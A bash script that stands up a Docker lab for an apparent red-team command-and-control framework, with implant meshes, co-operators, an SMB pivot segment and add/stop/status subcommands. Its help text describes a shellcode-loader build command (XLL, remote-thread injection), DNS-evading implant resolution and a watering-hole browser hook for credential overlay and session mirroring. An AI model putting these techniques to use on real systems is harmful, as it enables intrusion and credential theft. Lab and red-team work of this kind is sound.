    echo -e "    ${C_GRAY}${RELAYS} TCP victims and $((OVL_NODES + ${OVL_SEG_NODES:-0})) overlay ones into ONE mesh.${C_RESET}"
    echo -e "    ${C_GRAY}0. The overlay victims come in TWO groups, on purpose:${C_RESET}"
    echo -e "    ${C_GRAY}   ${C_CYAN}fld-a-ovl{1..${OVL_NODES}}${C_GRAY} share the mesh network — reached over the overlay,${C_RESET}"
    echo -e "    ${C_GRAY}   but an IP path to the operator exists and could be used.${C_RESET}"
    echo -e "    ${C_GRAY}   ${C_CYAN}fld-a-ovlseg{1..${OVL_SEG_NODES:-0}}${C_GRAY} live in ${C_CYAN}${OVL_SEG_NET}${C_GRAY} (${OVL_SEG_CIDR}) with NO${C_RESET}"
    echo -e "    ${C_GRAY}   route to the mesh at all. Both draw as trees, which is CORRECT — the${C_RESET}"
    echo -e "    ${C_GRAY}   console reports the address of the connection it holds, and both of${C_RESET}"
    echo -e "    ${C_GRAY}   those are overlay addresses. The difference is reachability, so the${C_RESET}"
    echo -e "    ${C_GRAY}   stage MEASURES it (scroll up) rather than trying to draw it.${C_RESET}"
    echo -e "    ${C_GRAY}1. Alice's topology panel draws the overlay victims as the ${C_CYAN}world tree${C_GRAY} with${C_RESET}"
    echo -e "    ${C_GRAY}   a raccoon riding in it, inside a hull labelled ${C_CYAN}overlay${C_GRAY}; the TCP ones stay${C_RESET}"
    echo -e "    ${C_GRAY}   raccoon heads in their ${C_CYAN}/24${C_GRAY}. Two transports, one mesh, told apart on sight.${C_RESET}"
    echo -e "    ${C_GRAY}2. ${C_CYAN}peers${C_GRAY} lists all of them; commands work the same either way — the${C_RESET}"
    echo -e "    ${C_GRAY}   transport is below the protocol, not beside it.${C_RESET}"
    echo -e "    ${C_GRAY}3. The overlay victims have ${C_CYAN}NO IP route${C_GRAY} to the operator. Their address is a${C_RESET}"
    echo -e "    ${C_GRAY}   key, not an address, which is why the console cannot place them in a /24.${C_RESET}"
    echo -e "    ${C_GRAY}4. The anchor itself stays a raccoon on purpose: an IP route to it exists, so${C_RESET}"
    echo -e "    ${C_GRAY}   \"reached only over the overlay\" is false for it. That is the rule, not a bug.${C_RESET}"
    echo -e "    ${C_GRAY}5. The peering URI names an ${C_CYAN}ADDRESS${C_GRAY}, not a hostname, and that is not a${C_RESET}"
    echo -e "    ${C_GRAY}   style choice: the rascal installs a ${C_CYAN}DoH-only resolver${C_GRAY} so the C2 name${C_RESET}"
    echo -e "    ${C_GRAY}   never reaches the local DNS server, with no fallback — so a name only${C_RESET}"
    echo -e "    ${C_GRAY}   the local network knows (a Docker container, an internal lab host) is${C_RESET}"
    echo -e "    ${C_GRAY}   resolvable by ${C_CYAN}getent${C_GRAY} and not by the implant. The dial just times out.${C_RESET}"
    echo -e "    ${C_GRAY}Build one yourself: ${C_CYAN}kitgen ovl-identity${C_GRAY} for the hub, then the Evasion Builder's${C_RESET}"
    echo -e "    ${C_GRAY}${C_CYAN}Transport${C_GRAY} section, or the ${C_CYAN}ratatoskr${C_GRAY} / ${C_CYAN}ratatoskr-hub${C_GRAY} presets.${C_RESET}"
    echo -e "    ${C_GRAY}Off with ${C_CYAN}OVL_NODES=0${C_GRAY}; the anchor then runs plain TCP as before.${C_RESET}"
    echo ""
}

print_zig_recipe() {
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}🛠  Zig / BOF Designer${C_RESET}"
    echo -e "    ${C_GRAY}In either operator UI: ${C_CYAN}Tools ▾ → BOF Designer${C_GRAY} → edit/pick a template → ${C_CYAN}Compile${C_GRAY} (zig) → Verify → Test-on-peer.${C_RESET}"
    echo -e "    ${C_GRAY}zig is baked into the operator image, so Compile/Verify run in-container (fail-honest if the mirror was down).${C_RESET}"
    echo ""
}

print_evasion_recipe() {
    echo -e "  ${C_GRAY}      Recipe: start a host controller (go run ./controller --graph), open its URL,${C_RESET}"
    echo -e "  ${C_GRAY}      Tools ▾ → Evasion Builder → shellcode mode → pick format/technique/gates → Execute.${C_RESET}"
    echo -e "  ${C_GRAY}      Or standalone: loader/sc/build.sh --embed blob --format xll --technique remote_thread --out loader.xll${C_RESET}"
}

do_start() {
    banner
    mkdir -p "$DEMO_DIR"
    resolve_keypairs
    show_keypair "alice (mesh A)" "$OPA_PUB" "$OPA_PRIV"
    show_keypair "bob (mesh B)"   "$OPB_PUB" "$OPB_PRIV"
    build_image
    if [ "$VNC_NODE" = "1" ]; then build_vnc_target_image; fi
    build_samba_image
    build_desk_target_image

    teardown
    # Pick free host ports so we coexist with other demos (multiplayer 8666/8667,
    # smb-browser 8677, ssh forwards, …) instead of failing on an allocated port.
    PORT_A="$(pick_free_port "$PORT_A")"
    local _pb="$PORT_B"; [ "$_pb" -le "$PORT_A" ] && _pb=$((PORT_A + 1))
    PORT_B="$(pick_free_port "$_pb")"
    local _pc="$PORT_C"; [ "$_pc" -le "$PORT_B" ] && _pc=$((PORT_B + 1))
    PORT_C="$(pick_free_port "$_pc")"
    local _pe="$EVASION_PORT"; [ "$_pe" -le "$PORT_C" ] && _pe=$((PORT_C + 1))
    EVASION_PORT="$(pick_free_port "$_pe")"
    # BEFORE start_mesh: the anchor is the overlay hub and needs the identity
    # the victims will pin, and a peering cannot name a key that does not exist.
    ovl_identity
    start_mesh a "$NET_A" "$PSK_A" alice "$PORT_A"
    start_mesh b "$NET_B" "$PSK_B" bob   "$PORT_B"
    # carol joins mesh A as a CO-OPERATOR (same PSK, her own key) — this is what
    # makes the demo multi-operator rather than two separate engagements.
    start_coop_operator fld-a-op2 "$NET_A" "$PSK_A" "${BOOT_a}" carol "$PORT_C" || true
    # The SMB segment comes up BEFORE the consoles, because the prefill presets
    # the SMB card offers are built from the pivot's peer id and the target's
    # segment address, and the controller reads them at start.
    start_smb_segment "${BOOT_a}" "$PSK_A"
    start_desk_target
    local _pf; _pf="$(smb_prefills_json)"
    start_operator_graph fld-a-op  "$OPA_PRIV" "$PORT_A" "alice" "$PSK_A" "$_pf"
    start_operator_graph fld-a-op2 "$OPC_PRIV" "$PORT_C" "carol" "$PSK_A" "$_pf"
    start_operator_graph fld-b-op  "$OPB_PRIV" "$PORT_B" "bob"   "$PSK_B"

    gowitness_smoke "$PORT_A" "alice"
    capset_smoke fld-a-op "$PSK_A" "${MIN_PEER_a:-}" "${R1_PEER_a:-}"
    rust_stage fld-a-op "$PSK_A" "${BOOT_a:-}" "${R1_PEER_a:-}"
    evasion_station
    multiop_stage
    smb_stage
    desk_stage
    bof_stage
    builder_stage
    intel_stage
    hooks_stage

    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}🌐 Three operators, two isolated meshes, three network segments${C_RESET}"
    echo -e "  ${C_CYAN}alice UI (mesh A)${C_RESET}   http://127.0.0.1:${PORT_A}   ${C_GRAY}net ${NET_A}${C_RESET}"
    echo -e "  ${C_CYAN}carol UI (mesh A)${C_RESET}   http://127.0.0.1:${PORT_C}   ${C_GRAY}net ${NET_A} — CO-OPERATOR: same mesh, own key${C_RESET}"
    echo -e "  ${C_CYAN}bob   UI (mesh B)${C_RESET}   http://127.0.0.1:${PORT_B}   ${C_GRAY}net ${NET_B}${C_RESET}"
    [ "$SMB" = "1" ] && echo -e "  ${C_CYAN}SMB segment${C_RESET}         ${NET_SEG} ${SEG_CIDR}   ${C_GRAY}reachable ONLY via fld-a-smbpivot${C_RESET}"
    [ "$EVASION" = "1" ] && echo -e "  ${C_CYAN}Evasion station${C_RESET}     see the 🧪 block above (host-side build host)"
    echo -e "  ${C_CYAN}Victims/mesh${C_RESET}       ${RELAYS}× relay rascal$([ "$VNC_NODE" = 1 ] && echo " + 1× VNC target")  ${C_GRAY}(PSK-private, DHT bootstrap)${C_RESET}"
    echo -e "  ${C_GRAY}The two meshes use different PSKs → different libp2p pnets → they never see each other.${C_RESET}"
    print_multiop_recipe
    print_smb_recipe
    print_capset_recipe
    print_ovl_recipe
    print_vnc_recipe
    print_witness_recipe
    print_zig_recipe
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}\xF0\x9F\x93\xA1 Threat Intel Feeds${C_RESET}   ${C_GRAY}Tools \xE2\x96\xBE \xE2\x86\x92 \xF0\x9F\x93\xA1 Intel Feeds${C_RESET}"
    if [ "$INTEL" = "1" ]; then
        echo -e "    ${C_GRAY}29 public sources (28 enabled) in an encrypted corpus of its own at${C_RESET}"
        echo -e "    ${C_GRAY}/root/.raccoons-den/intel.db inside fld-a-op. Matching is LOCAL; the watch${C_RESET}"
        echo -e "    ${C_GRAY}list never leaves the container. Terminal: ${C_RESET}intel \xC2\xB7 intel alerts \xC2\xB7 intel feeds"
    else
        echo -e "    ${C_GRAY}Skipped (INTEL=0). Open the card and press Refresh to fetch \xE2\x80\x94 that egresses.${C_RESET}"
    fi
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}\xF0\x9F\xAA\x9D Browser hooks / watering hole${C_RESET}"
    if [ "$HOOKS" = "1" ]; then
        echo -e "    ${C_GRAY}Compromised news site + support desk, a real Chromium hooked through it:${C_RESET}"
        echo -e "    ${C_GRAY}targeting \xC2\xB7 overlay credential \xC2\xB7 session mirror \xC2\xB7 intranet probe, run once each.${C_RESET}"
        echo -e "    ${C_GRAY}Victim DevTools: ${C_RESET}http://127.0.0.1:${HOOK_CDP:-9333}${C_GRAY} \xE2\x80\x94 see what the VICTIM sees.${C_RESET}"
        echo -e "    ${C_GRAY}The sites themselves: ${C_RESET}http://127.0.0.1:${HOOK_SITE:-8080}/news${C_GRAY} (watering hole) and ${C_RESET}/queue${C_GRAY} (target desk).${C_RESET}"
        echo -e "    ${C_GRAY}Re-run on its own: ${C_RESET}./scripts/browser-hook-demo.sh"
    else
        echo -e "    ${C_GRAY}Skipped (HOOKS=0). Run it separately:${C_RESET} ./scripts/browser-hook-demo.sh"
    fi
    echo ""
    echo -e "  ${C_GRAY}Stop with:${C_RESET} $0 stop"
    echo ""
}

# ── ADDITIVE SUBCOMMANDS ──────────────────────────────────────────────────
#
#  WHY THESE EXIST. `start` begins with `teardown`: it destroys every fld-*
#  container and both networks before it builds anything. That is right for a
#  reproducible demo and wrong for the common case of "this is running, I want
#  one more victim" or "I want the Evasion station against what is already up".
#  Without them the only way to add a node was to lose everything else —
#  including, in this lab, seven days of accumulated state.
#
#  WHAT THEY REFUSE TO DO. They never claim success for a container that started
#  but did not join. `docker run` succeeding means a process exists; it says
#  NOTHING about whether the rascal reached the anchor, got through the pnet with
#  the right PSK, and appeared in the mesh. Those are different facts, and the
#  second is the one the operator cares about — so the peer count is read before
#  and after, and a node that never shows up is reported as a failure with its
#  own logs.

# load_cached_keys reads the PSKs of the RUNNING demo. Without them a new
# container would be built with a fresh PSK, join a private network of one, and
# look exactly like a node that failed for some other reason.
load_cached_keys() {
    if [ ! -f "$KEY_ENV" ]; then
        echo -e "  ${C_RED}✗${C_RESET} no cached keys at ${KEY_ENV}" >&2
        echo -e "  ${C_GRAY}  The PSKs of the running meshes are not recoverable from the" >&2
        echo -e "  ${C_GRAY}  containers, so a node added now would join a private network of" >&2
        echo -e "  ${C_GRAY}  one and look like a node that failed. Run '$0 start' first.${C_RESET}" >&2
        return 1
    fi
    # shellcheck disable=SC1090
    . "$KEY_ENV"
    if [ -z "${PSK_A:-}" ] || [ -z "${PSK_B:-}" ]; then
        echo -e "  ${C_RED}✗${C_RESET} ${KEY_ENV} has no PSK_A/PSK_B" >&2
        return 1
    fi
    return 0
}

# mesh_ui_port echoes the host port the given mesh's console is published on,
# read from Docker rather than from this script's defaults — pick_free_port may
# have moved it, and guessing would make every later check probe the wrong UI.
mesh_ui_port() {
    local id="$1"
    # `|| true` for the same reason as mesh_peer_count: a probe must not be able
    # to end the script under `set -e`.
    "$DOCKER" port "fld-${id}-op" 2>/dev/null |
        sed -n 's/.*127\.0\.0\.1:\([0-9]*\)$/\1/p' | head -1 || true
    return 0
}

# mesh_peer_count echoes how many peers that mesh's controller can see, or "" if
# the console does not answer.
#
# THE TIMEOUT IS 45s AND THAT IS NOT PADDING. /api/peers does not read a cache:
# it queries the live mesh, so its latency grows with the node count. MEASURED on
# this lab with 13 nodes: 12.0s, 13.2s and 18.0s for three consecutive calls. A
# 10s limit — the first value here — made the probe time out and the script then
# reported "the mesh UI did not answer", which was false.
#
# IT NEVER FAILS THE CALLER. Under `set -euo pipefail` a curl exit of 28 inside a
# command substitution killed the whole script after the banner and printed
# nothing at all: the most confusing possible failure. A probe that cannot
# answer returns an empty string, and the caller decides what that means.
mesh_peer_count() {
    local port="$1"
    [ -n "$port" ] || return 0
    curl -s -m 45 "http://127.0.0.1:${port}/api/peers" 2>/dev/null |
        python3 -c 'import json,sys
try:
    d = json.loads(sys.stdin.read().lstrip("\ufeff"))
    print(len(d if isinstance(d, list) else (d.get("peers") or [])))
except Exception:
    pass' 2>/dev/null || true
    return 0
}

# next_victim_index echoes the first unused fld-<id>-r<N> index, so adding does
# not collide with the nodes already there.
next_victim_index() {
    local id="$1" i=1
    while "$DOCKER" inspect "fld-${id}-r${i}" >/dev/null 2>&1; do
        i=$((i + 1))
    done
    echo "$i"
}

do_add() {
    local id="${1:-a}" count="${2:-1}"
    banner
    case "$id" in
        a|b) ;;
        *) echo -e "  ${C_RED}✗${C_RESET} mesh must be 'a' or 'b', got '${id}'" >&2; exit 2 ;;
    esac
    case "$count" in
        ''|*[!0-9]*) echo -e "  ${C_RED}✗${C_RESET} count must be a number, got '${count}'" >&2; exit 2 ;;
    esac
    [ "$count" -ge 1 ] || { echo -e "  ${C_RED}✗${C_RESET} count must be >= 1" >&2; exit 2; }

    # THE ANCHOR MUST BE UP. A victim bootstrapped at a dead anchor starts
    # cleanly and joins nothing, which is the most misleading possible outcome.
    if ! "$DOCKER" inspect -f '{{.State.Running}}' "fld-${id}-op" 2>/dev/null | pmatch true; then
        echo -e "  ${C_RED}✗${C_RESET} mesh ${id} is not running (fld-${id}-op is down)." >&2
        echo -e "  ${C_GRAY}  A victim bootstrapped at a dead anchor starts cleanly and joins" >&2
        echo -e "  ${C_GRAY}  nothing. Start the demo first:${C_RESET} $0 start" >&2
        exit 1
    fi
    load_cached_keys || exit 1

    local net psk
    if [ "$id" = "a" ]; then net="$NET_A"; psk="$PSK_A"; else net="$NET_B"; psk="$PSK_B"; fi

    # The anchor's peer id and multiaddr, read from its own log — the same source
    # start_mesh uses, so an added node bootstraps exactly as an original one.
    local peerid
    peerid="$("$DOCKER" logs "fld-${id}-op" 2>&1 |
        sed -n 's/.*Node started: \([0-9A-Za-z]*\).*/\1/p' | head -1)"
    if [ -z "$peerid" ]; then
        echo -e "  ${C_RED}✗${C_RESET} cannot read fld-${id}-op's peer id from its log." >&2
        echo -e "  ${C_GRAY}  Without the anchor's multiaddr there is nothing to bootstrap at.${C_RESET}" >&2
        exit 1
    fi
    local boot="/dns4/fld-${id}-op/tcp/4001/p2p/${peerid}"

    local img; img="$(IMAGE)"
    if ! "$DOCKER" image inspect "$img" >/dev/null 2>&1; then
        echo -e "  ${C_RED}✗${C_RESET} the image ${img} is not built." >&2
        echo -e "  ${C_GRAY}  Adding a node reuses the image the running demo was built from;" >&2
        echo -e "  ${C_GRAY}  it does not rebuild it. Run '$0 start' once.${C_RESET}" >&2
        exit 1
    fi

    local port before
    port="$(mesh_ui_port "$id")"
    before="$(mesh_peer_count "$port")"
    echo -e "  ${C_GRAY}mesh ${id}: anchor fld-${id}-op, net ${net}, UI port ${port:-?}${C_RESET}"
    echo -e "  ${C_GRAY}peers before: ${before:-unknown}${C_RESET}"
    echo ""

    local started=() i n name
    for n in $(seq 1 "$count"); do
        i="$(next_victim_index "$id")"
        name="fld-${id}-r${i}"
        if ! "$DOCKER" run -d --name "$name" --network "$net" --restart unless-stopped \
                --platform "linux/${ARCH}" \
                "$img" --discovery dht --bootstrap "$boot" --relay --psk "$psk" --debug >/dev/null 2>&1; then
            echo -e "  ${C_RED}✗${C_RESET} ${name}: docker run failed"
            continue
        fi
        started+=("$name")
        echo -e "  ${C_GRAY}·${C_RESET} ${name} container up"
    done
    [ ${#started[@]} -gt 0 ] || { echo -e "  ${C_RED}✗${C_RESET} nothing started"; exit 1; }

    # ── and now the only question that matters ────────────────────────────
    #
    # A container being up is not a node being in the mesh. Each one has to
    # report its own peer id (it started libp2p) AND the mesh's peer count has
    # to rise (it got through the pnet and reached the anchor). Reporting the
    # first as success is what makes a PSK mismatch look like a healthy node.
    echo ""
    echo -e "  ${C_GRAY}waiting for each node to report a peer id…${C_RESET}"
    local joined=() stuck=()
    for name in "${started[@]}"; do
        local pid="" k
        for k in $(seq 1 40); do
            pid="$("$DOCKER" logs "$name" 2>&1 |
                sed -n 's/.*Node started: \([0-9A-Za-z]*\).*/\1/p' | head -1 || true)"
            [ -n "$pid" ] && break
            sleep 1
        done
        if [ -n "$pid" ]; then
            joined+=("$name")
            echo -e "  ${C_GREEN}✓${C_RESET} ${name} peer ${pid}"
        else
            stuck+=("$name")
            echo -e "  ${C_RED}✗${C_RESET} ${name} never reported a peer id in 40s"
            "$DOCKER" logs --tail 6 "$name" 2>&1 | sed 's/^/        /'
        fi
    done

    local after delta=""
    local w
    for w in $(seq 1 20); do
        after="$(mesh_peer_count "$port")"
        if [ -n "$after" ] && [ -n "$before" ] && [ "$after" -gt "$before" ]; then break; fi
        sleep 2
    done
    echo ""
    if [ -n "$before" ] && [ -n "$after" ]; then
        delta=$((after - before))
        local sign=""; [ "$delta" -gt 0 ] && sign="+"
        echo -e "  ${C_GRAY}peers: ${before} → ${after} (${sign}${delta})${C_RESET}"
        if [ "$delta" -lt ${#joined[@]} ]; then
            echo -e "  ${C_YELLOW}!${C_RESET} ${#joined[@]} node(s) started libp2p but the mesh only grew by ${delta}."
            echo -e "  ${C_GRAY}  A node that runs and does not appear is usually a PSK or network" >&2
            echo -e "  ${C_GRAY}  mismatch: it is on a private network of its own. The count above is" >&2
            echo -e "  ${C_GRAY}  the mesh's own answer, not this script's opinion.${C_RESET}" >&2
        fi
    else
        echo -e "  ${C_YELLOW}!${C_RESET} the mesh UI on port ${port:-?} did not answer, so whether these"
        echo -e "  ${C_GRAY}  nodes actually JOINED is unverified. The containers are up; that is a${C_RESET}"
        echo -e "  ${C_GRAY}  different fact and this script will not report it as the same one.${C_RESET}"
    fi
    [ ${#stuck[@]} -eq 0 ] || exit 1
    echo ""
    echo -e "  ${C_GRAY}Remove one again with:${C_RESET} $DOCKER rm -f <name>"
    echo ""
}

do_evasion() {
    banner
    # The station builds on the HOST (the repo, nim and mingw live here), so it
    # needs nothing from the containers — but it is published on a host port, and
    # that port must not land on a running console.
    if ! load_cached_keys; then
        echo -e "  ${C_GRAY}  The station runs its own controller with its own PSK, so cached" >&2
        echo -e "  ${C_GRAY}  keys are not strictly required — but without them this would not" >&2
        echo -e "  ${C_GRAY}  be the same demo, so it stops rather than quietly differing.${C_RESET}" >&2
        exit 1
    fi
    # Step past the DEMO's OWN consoles, then find a free port.
    #
    # ONLY fld-* CONTAINERS ARE CONSULTED, and that is the whole point. The first
    # version took the highest 127.0.0.1 port published by ANY container and added
    # one. MEASURED on this host: Colima publishes an ephemeral mapping at 49614,
    # so the station was handed 49615 — a correct, free, and completely unmemorable
    # port in the ephemeral range, where it also risks colliding with an outbound
    # socket the kernel hands out a minute later. What was meant was "past the
    # demo's consoles", which are 8676-8679 here.
    local p=8676 used
    used="$(for _c in $("$DOCKER" ps --format '{{.Names}}' 2>/dev/null | grep '^fld-' || true); do
                "$DOCKER" port "$_c" 2>/dev/null |
                    sed -n 's/.*127\.0\.0\.1:\([0-9]*\)$/\1/p'
            done | sort -n | tail -1)"
    # Ignore anything already in the ephemeral range: a console there would be a
    # port the kernel may also hand to an outbound connection.
    if [ -n "$used" ] && [ "$used" -ge 8676 ] && [ "$used" -lt 32768 ]; then
        p=$((used + 1))
    fi
    EVASION_PORT="$(pick_free_port "$p")"
    if [ -z "$EVASION_PORT" ] || [ "$EVASION_PORT" -ge 32768 ]; then
        echo -e "  ${C_RED}✗${C_RESET} no free port below the ephemeral range found near ${p}." >&2
        exit 1
    fi
    EVASION=1
    echo -e "  ${C_GRAY}station port ${EVASION_PORT} (past the demo's own consoles)${C_RESET}"
    evasion_station
}

do_stop() {
    banner
    echo -e "  ${C_GRAY}Tearing down containers + networks...${C_RESET}"
    teardown
    # The hook scenario's victim is not an fld-* container, so the generic
    # teardown misses it — a browser left hooked after `stop` is exactly the kind
    # of leftover this framework complains about elsewhere.
    "$DOCKER" rm -f "${VICTIM:-hook-demo-victim}" >/dev/null 2>&1 || true
    "$DOCKER" network rm "$NET_A" >/dev/null 2>&1 || true
    "$DOCKER" network rm "$NET_B" >/dev/null 2>&1 || true
    # The pinned-CIDR SMB segment. Leaving it behind would hold 10.77.42.0/24 and
    # make the next `start` fall back to "another network already owns it".
    "$DOCKER" network rm "$NET_SEG" >/dev/null 2>&1 || true
    # Same for the segregated overlay segment, and for the same reason: a
    # leftover network holding 10.88.7.0/24 turns the next run's overlay
    # segment into a skipped stage with a confusing message.
    "$DOCKER" network rm "$OVL_SEG_NET" >/dev/null 2>&1 || true
    # The station, through the reaper: the pid file alone cannot see an orphan,
    # and the old message announced success because the file EXISTED.
    local station_killed; station_killed="$(reap_evasion_station)"
    if [ "$station_killed" != "0" ]; then
        echo -e "  ${C_GRAY}Evasion station stopped (${station_killed} process(es)).${C_RESET}"
    fi

    # The closing mark reflects the outcome. It used to be a hardcoded red cross
    # on every stop, so the run that left two implants behind looked exactly
    # like a clean one.
    local left; left="$("$DOCKER" ps -a --filter "name=^/fld-" --format '{{.Names}}' 2>/dev/null | grep -c . || true)"
    local host_left; host_left="$(pgrep -f "$DEMO_DIR/evasion/" 2>/dev/null | grep -c . || true)"
    if [ "$left" = "0" ] && [ "$host_left" = "0" ]; then
        echo -e "  ${C_GREEN}✓${C_RESET} demo stopped"
    else
        echo -e "  ${C_RED}✗${C_RESET} demo stopped, but ${left} fld-* container(s) and ${host_left} host process(es) remain"
    fi
    echo ""
}

do_status() {
    banner
    "$DOCKER" ps --filter "name=fld-" --filter "name=hook-demo-" \
        --format "  {{.Names}}\t{{.Status}}\t{{.Ports}}" 2>/dev/null || echo "  (none running)"
    echo ""
    # THE HOST SIDE, which listed nothing until 2026-12-13 — which is why nine
    # days of leftover station processes went unnoticed: no command would have
    # shown them.
    local station; station="$(pgrep -lf "$DEMO_DIR/evasion/" 2>/dev/null || true)"
    if [ -n "$station" ]; then
        echo -e "  ${C_YELLOW}Host-side Evasion station (stop with '$0 stop'):${C_RESET}"
        echo "$station" | awk '{print "    " $0}'
    else
        echo -e "  ${C_GRAY}Host-side Evasion station: not running${C_RESET}"
    fi
    echo ""
    [ -f "$KEY_ENV" ] && echo -e "  ${C_GRAY}Operator keys (cached):${C_RESET} $KEY_ENV"
    echo ""
}

do_keys() {
    [ -f "$KEY_ENV" ] || { echo "no cached keys at $KEY_ENV — run 'start' first" >&2; exit 1; }
    # shellcheck disable=SC1090
    . "$KEY_ENV"
    banner
    show_keypair "alice (mesh A)" "$OPA_PUB" "$OPA_PRIV"
    show_keypair "bob (mesh B)"   "$OPB_PUB" "$OPB_PRIV"
}

case "${1:-start}" in
    start)  do_start ;;
    stop)   do_stop ;;
    status) do_status ;;
    keys)   do_keys ;;
    # ADDITIVE, so neither destroys what is already running. `start` begins with
    # a teardown; these do not.
    add)     shift; do_add "$@" ;;
    evasion) do_evasion ;;
    *) echo "Usage: $0 [start|stop|status|keys|add [a|b] [n]|evasion]"
       echo ""
       echo "  start     build + run the whole demo. DESTRUCTIVE: tears down every"
       echo "            fld-* container and both networks first."
       echo "  add       add [n] more victim rascals to a RUNNING mesh (default: a, 1)."
       echo "            Joins the existing mesh with its cached PSK and verifies the"
       echo "            mesh's peer count actually rose — a container that starts and"
       echo "            does not join is reported as a failure, not as success."
       echo "  evasion   run only the host-side Evasion build station against what is"
       echo "            already up, on a port past everything the demo published."
       exit 1 ;;
esac
